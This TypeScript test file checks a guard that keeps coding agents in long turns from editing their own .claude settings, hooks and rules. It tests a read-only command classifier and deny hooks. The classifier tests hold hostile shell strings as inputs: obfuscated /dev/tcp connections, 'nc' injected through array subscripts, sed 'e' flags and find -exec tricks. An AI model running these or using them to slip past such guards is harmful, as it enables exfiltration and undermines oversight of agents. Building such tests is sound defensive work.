import { spawnSync } from 'node:child_process'
import { mkdirSync, mkdtempSync, readdirSync, realpathSync, rmSync, symlinkSync } from 'node:fs'
import { createRequire } from 'node:module'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { fileURLToPath } from 'node:url'
import fc from 'fast-check'
import { afterEach, beforeEach, expect, test } from 'vitest'
import { onlyReads } from '../../src/runtimes/coding/asks/only-reads.ts'
import {
  keptInCommand,
  keptPath,
  PROJECT_SETTINGS_BUT_COPIES,
  type Kept,
} from '../../src/runtimes/coding/asks/protected.ts'
import { claudeLong } from '../../src/runtimes/coding/long-work/claude-long.ts'
import { BackgroundPlaces } from '../../src/runtimes/coding/long-work/slots.ts'
import { realOf } from '../../src/runtimes/coding/asks/files.ts'
import { refusal, kept as keptHere } from './coding-ask-question-helpers.ts'

// LW-2: no agent of a long turn changes what decides about it, though the copies its own agents work in are below `.claude`.

let dir: string
let kept: Kept
beforeEach(() => {
  dir = realpathSync(mkdtempSync(join(tmpdir(), 'score-settings-')))
  mkdirSync(join(dir, '.claude', 'worktrees', 'agent-a'), { recursive: true })
  symlinkSync('.claude', join(dir, 'link'))
  symlinkSync('../..', join(dir, '.claude', 'worktrees', 'up'))
  kept = {
    ...{ folders: [], files: [], settings: [], home: '/home/sam', real: realOf },
    copies: true,
  }
})
afterEach(() => rmSync(dir, { recursive: true, force: true }))

const plain = fc.stringMatching(/^[A-Za-z0-9_-]{1,8}(?:\.[a-z]{1,3})?$/)
const near = fc
  .tuple(fc.nat(9), fc.string({ unit: fc.constantFrom(...'worktesx-1'), maxLength: 4 }))
  .map(([n, more]) => 'worktrees'.slice(0, n) + more)
  .filter((name) => name !== '' && !name.startsWith('-'))
const name = fc.oneof(near, plain).filter((one) => one !== 'worktrees' && !one.startsWith('-'))
const below = fc.array(plain, { maxLength: 2 })
const WRITERS = [
  (path: string) => `cp -r x ${path}`,
  (path: string) => `mv x "${path}"`,
  (path: string) => `ln -s ../x ${path}`,
  (path: string) => `tar -xf a.tar -C${path}`,
  (path: string) => `cp -t${path} x`,
  (path: string) => `echo x >${path}`,
  (path: string) => `cat a 2>/dev/null >>${path}`,
  (path: string) => `cd ${path} && touch x`,
  (path: string) => `node -e 'require("fs").writeFileSync("${path}", "")'`,
]

test('LW2-k: a name in .claude is refused whatever it is called, by path and in a command, and a copy is open', () => {
  fc.assert(
    fc.property(name, below, fc.constantFrom(...WRITERS), (one, rest, writer) => {
      const inside = ['.claude', one, ...rest].join('/')
      for (const path of [
        inside,
        join(dir, inside),
        `.claude/worktrees/agent-a/${inside}`,
        `.claude/worktrees/up/${inside}`,
        `link/${one}`,
      ]) {
        expect(keptPath(path, dir, kept), path).toBe(true)
        expect(keptInCommand(writer(path), dir, kept), writer(path)).not.toBeNull()
        expect(onlyReads(writer(path)), writer(path)).toBe(false)
      }
      const open = ['.claude/worktrees/agent-a', ...rest, 'x.ts'].join('/')
      expect(keptPath(open, dir, kept), open).toBe(false)
      expect(keptInCommand(`cp x ${open}`, dir, kept)).toBeNull()
      // Only long work has copies there.
      expect(keptPath(open, dir, { ...kept, copies: false })).toBe(true)
    }),
  )
})

test('nor by the folder itself, a link, a pattern, or a name that can’t be read', () => {
  for (const command of [
    'cp -r x .claude',
    'mv x link',
    'cd link && cp x y',
    'cd .claude/worktrees/agent-a && cp x ../../skills',
    'cp x .claude/worktrees/../skills',
    'cp x .claude/worktrees',
    'cp x .claude/worktrees/$UP/skills',
    'cp x .claude/worktrees/agent-a/$UP/$UP/skills',
    'cp x .claude/worktrees/.*/skills',
    'rm -rf .c*',
    'cp x .cl{aude,}/skills',
    'cp x .CLAUDE/skills',
    'cat a > .mcp.json',
    'cp x .codex',
  ])
    expect(keptInCommand(command, dir, kept), command).not.toBeNull()
  for (const command of [
    'pnpm test',
    'git -C .claude/worktrees/agent-a diff',
    'git merge worktree-agent-a',
    'cp -r src out',
  ])
    expect(keptInCommand(command, dir, kept), command).toBeNull()
})

test('Score’s own answer says the same, and only in long work leaves the copies open', () => {
  const inLong = { kept: { ...keptHere, copies: true } }
  for (const command of WRITERS.map((writer) => writer('.claude/unheard-of')))
    expect(refusal('Bash', { command }, inLong), command).toMatch(/^Score keeps this/)
  const file = (path: string) => ({ file_path: path, content: 'x' })
  expect(refusal('Write', file('.claude/unheard-of/x'), inLong)).toMatch(/^Score keeps this/)
  expect(refusal('Write', file('.claude/worktrees/a/x.ts'), inLong)).toBeNull()
  expect(refusal('Write', file('.claude/worktrees/a/x.ts'))).toMatch(/^Score keeps this/)
})

test('looking is no writing, unless it writes too', () => {
  for (const command of [
    'cat .claude/settings.json | head -5',
    'ls -la .claude 2>/dev/null | sort',
    'cd .claude && ls 2>&1',
    'git -C .claude/worktrees/agent-a log -1',
    'sed -n 1,20p .claude/settings.json',
    'echo a/b | sed "s/.*//"',
    'grep -r "a|b" .claude',
    'cat < .claude/settings.json',
    '[ -f .claude/settings.json ]',
    'printf "%s" "$HOME"',
    "sed -n -E 's|a/b|c|gp' .claude/settings.json",
    'git log --oneline -3',
    "rg -g '*.{ts,tsx}' foo",
    "rg 'a{1,3}'",
    "sed -n '10,20p;30,40p' a",
    'sed -n "/x/p" a',
    "sed -n '$p' a",
    'sed "s/a$/b/;/^#/d" a',
    'LC_ALL=C sort a',
    '(cd src && git diff HEAD~2) | head',
    'cat $HOME/a "$PWD" ${HOME}',
    'find "$HOME/a" -name "*.ts"',
    "cat <<'E'\n$(cp x .claude)\nE",
    'cat <<E\nplain\nE',
    'rg foo \\\n  src # why',
  ])
    expect(onlyReads(command), command).toBe(true)
  for (const command of [
    'cat a > .claude/x',
    'cat a | tee .claude/x',
    'sort a -o .claude/x',
    'find .claude -name a -delete',
    'find . -exec cp {} .claude \\;',
    'sed -i s/a/b/ .claude/x',
    'sed "w .claude/x" a',
    'git diff --output=.claude/x',
    'git checkout .claude',
    'ls "$(cp x .claude)"',
    './cat .claude',
    '$X .claude',
    // The shell opens a connection, however the name is written.
    'cat < /dev/t""cp/192.0.2.1/80',
    'cat < /dev/t\\cp/192.0.2.1/80',
    'cat <"/dev/"tcp/192.0.2.1/80',
    "cat < $'/dev/\\x74cp/192.0.2.1/80'",
    'cat < /dev/$X/192.0.2.1/80',
    'cat < {/dev/tcp/192.0.2.1/80,}',
    'cat < /dev/udp/192.0.2.1/80',
    // The text of a name is run as a command.
    "test -v 'a[$(nc h 80)]'",
    "[ -v 'a[$(nc h 80)]' ]",
    "test {-v,'a[`nc h 80`]'}",
    "printf -v 'a[$(nc h 80)]' x",
    "printf '-v' 'a[$(nc h 80)]' x",
    "[[ 'a[$(nc h 80)]' -eq 1 ]]",
    "cat='a[$(nc h 80)]'; ((cat))",
    "echo ${x:='a[$(nc h 80)]'}; echo $((x))",
    "echo $['a[$(nc h 80)]']",
    // Options that aren't seen as such, shortened ones, and scripts that do more.
    'find . {-exec,nc,h,80,\\;}',
    'find . $(echo -exec nc h 80)',
    'sort --comp=./x a',
    'git diff --ext',
    'git show --textconv',
    "sed '1e nc h 80' a",
    "sed 's/a/b/e' a",
    "sed -n 1p -e '1e nc h 80' a",
    'sed "w link/x" a',
    'GIT_EXTERNAL_DIFF=./x git diff',
    // What the shell works out, wherever it stands (AM-9).
    "cat <<< ${x:='a[$(cp y .claude/z)]'}$((x))",
    'cat <<E\n${x:=a[\\$(cp y .claude/z)]}$((x))\nE',
    'sed "s|.*|cp y .claude/z$(printf \'\\174e\\n#\')|" a',
    'cat <<< $HOME',
    'cat < $HOME',
    'sed -n "$X" a',
    'cat {a,b}',
    'cat *.ts',
    '((cat))',
    // A carriage return is a space to some readers, and a part of the word to bash.
    'echo a \r# ; cp x .claude/z',
    // Names that the command itself fills.
    'echo -delete; find . "$_"',
    "find . -name 'x -delete' $BASH_COMMAND",
    'printf %s%n .claude PATH; cat a',
    'LC_ALL=-delete; find . $LC_ALL',
    'tree -R -L 1 -H x .claude',
    "sed '/a/w .claude/x' a",
    "sed 's/[/]/e' a",
    "sed 'p;e cp x .claude' a",
    'cat "a',
    '',
  ])
    expect(onlyReads(command), command).toBe(false)
})

/** The hooks as they stand in the settings of a long turn, run as Claude Code runs them. */
function hooks(tool: string, input: object, cwd = dir) {
  const places = new BackgroundPlaces(join(dir, 'places'))
  const settings = JSON.parse(claudeLong.settings([], [], places.hook())) as {
    hooks: {
      PreToolUse: { matcher: string; hooks: { command: string; onFailure: string }[] }[]
    }
  }
  return settings.hooks.PreToolUse.filter(({ matcher }) => matcher.split('|').includes(tool))
    .flatMap((one) => one.hooks)
    .map(({ command, onFailure }) => {
      const { status, stdout } = spawnSync('sh', ['-c', command], {
        ...{ cwd, encoding: 'utf8' },
        input: JSON.stringify({ tool_name: tool, tool_input: input, tool_use_id: 't', cwd }),
      })
      if (status !== 0) return onFailure
      return stdout === '' ? 'ok' : /"permissionDecision":"(\w+)"/.exec(stdout)?.[1]
    })
}

test('Claude Code itself is told no before the call, also where it wouldn’t ask', () => {
  const copy = join(dir, '.claude', 'worktrees', 'agent-a')
  expect(hooks('Bash', { command: 'cp -r x .claude' })).toEqual(['ok', 'deny'])
  expect(hooks('Bash', { command: 'cp x ../../skills' }, copy)).toEqual(['ok', 'deny'])
  expect(hooks('Bash', { command: 'cat .claude/settings.json' })).toEqual(['ok', 'ok'])
  expect(hooks('Bash', { command: 'pnpm test' }, copy)).toEqual(['ok', 'ok'])
  // These passed for looking, so what they name wasn't looked at.
  for (const command of [
    'sed "w link/x" a',
    "test -v 'a[$(cp x .claude/skills)]'",
    'find . {-exec,cp,x,.claude/skills,\\;}',
  ])
    expect(hooks('Bash', { command }), command).toEqual(['ok', 'deny'])
  // The longest that Linux may start, and one that nobody reads.
  const long = (bytes: number) => 'echo '.padEnd(bytes, 'a')
  expect(hooks('Bash', { command: long(128 * 1024) })).toEqual(['ok', 'ok'])
  expect(hooks('Bash', { command: long(128 * 1024 + 1) })).toEqual(['ok', 'deny'])
  for (const tool of ['Write', 'Edit', 'MultiEdit'])
    expect(hooks(tool, { file_path: join(dir, '.claude', 'unheard-of') })).toEqual(['deny'])
  expect(hooks('NotebookEdit', { notebook_path: join(dir, 'link', 'a.ipynb') })).toEqual(['deny'])
  expect(hooks('Write', { file_path: join(copy, 'x.ts') }, copy)).toEqual(['ok'])
  // Input it can't read is refused.
  expect(hooks('Write', { path: 'x' })).toEqual(['block'])
}, 30_000)

test('the program’s own rules read the same in each version of the library for them that is here', () => {
  const store = fileURLToPath(new URL('../../../../node_modules/.pnpm/', import.meta.url))
  const versions = readdirSync(store).filter((one) => one.startsWith('ignore@'))
  expect(versions.length).toBeGreaterThan(0)
  expect(PROJECT_SETTINGS_BUT_COPIES.join('')).not.toMatch(/[[\]!]/)
  type Rules = { add(rules: readonly string[]): Rules; ignores(path: string): boolean }
  for (const version of versions) {
    const make = createRequire(import.meta.url)(
      join(store, version, 'node_modules/ignore'),
    ) as () => Rules
    const rules = make().add(PROJECT_SETTINGS_BUT_COPIES)
    for (const path of [
      ...['settings.json', 'settings.local.json', 'hooks/a.sh', 'rules/a.md', 'skills/a/SKILL.md'],
      ...[
        'agents/a.md',
        'commands/a.md',
        'plugins/a/b',
        'CLAUDE.md',
        'CLAUDE.local.md',
        'new.json',
      ],
    ])
      for (const at of ['', 'sub/', '.claude/worktrees/agent-a/'])
        expect(rules.ignores(`${at}.claude/${path}`), `${version}: ${at}${path}`).toBe(true)
    for (const path of ['.mcp.json', 'sub/.codex/config.toml'])
      expect(rules.ignores(path), `${version}: ${path}`).toBe(true)
    for (const path of [
      '.claude/worktrees/agent-a/src/a.ts',
      '.claude/worktrees/agent-a/README.md',
    ])
      expect(rules.ignores(path), `${version}: ${path}`).toBe(false)
  }
})
